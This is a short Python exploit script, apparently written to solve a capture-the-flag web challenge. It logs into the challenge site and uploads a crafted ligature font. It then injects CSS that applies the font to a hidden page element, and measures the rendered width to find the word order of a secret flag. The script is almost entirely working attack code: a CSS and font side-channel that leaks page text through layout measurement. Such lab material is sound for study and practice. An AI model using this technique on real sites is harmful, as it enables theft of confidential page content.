#!/usr/bin/env python3
"""Upload a ligature font whose width reveals the word order, then measure."""
import requests, json
from review_measure import measure

WEB = 'https://web-cursor-parallax.challenges.bsides.shellmates.club'
VID = json.load(open('video2.json'))['video']

user, pw = open('account2.txt').read().split()
s = requests.Session()
s.post(WEB + '/login', data={'username': user, 'password': pw})
with open('ligtest2.ttf', 'rb') as fh:
    r = s.post(f'{WEB}/studio/videos/{VID}/assets',
               files={'files': ('ligtest2.ttf', fh.read(), 'font/ttf')})
print('upload', r.status_code, flush=True)

css = (f'@font-face{{font-family:probe;src:url(/assets/{VID}/ligtest2.ttf)}}'
       ' .audit-mark{font-family:probe !important;font-size:20px !important}'
       ' .audit-label,.audit-note{display:none !important}'
       ' html,body{overflow:hidden !important}'
       ' .review-attachment{flex-basis:1200px !important;width:1200px !important}'
       ' .review-attachment iframe{width:1200px !important}')
res = measure(css, video_id=VID, account='account2.txt')
print('result:', res, flush=True)
if res:
    x = res[0]
    table = {'B': 'th3_curs0r_kn0ws_th3_w4y', '23': 'th3_th3_curs0r_kn0ws_w4y'}
    print('x:', x, flush=True)
    print('B would be ~536 (drop 90), 23 would be ~506 (drop 60)', flush=True)
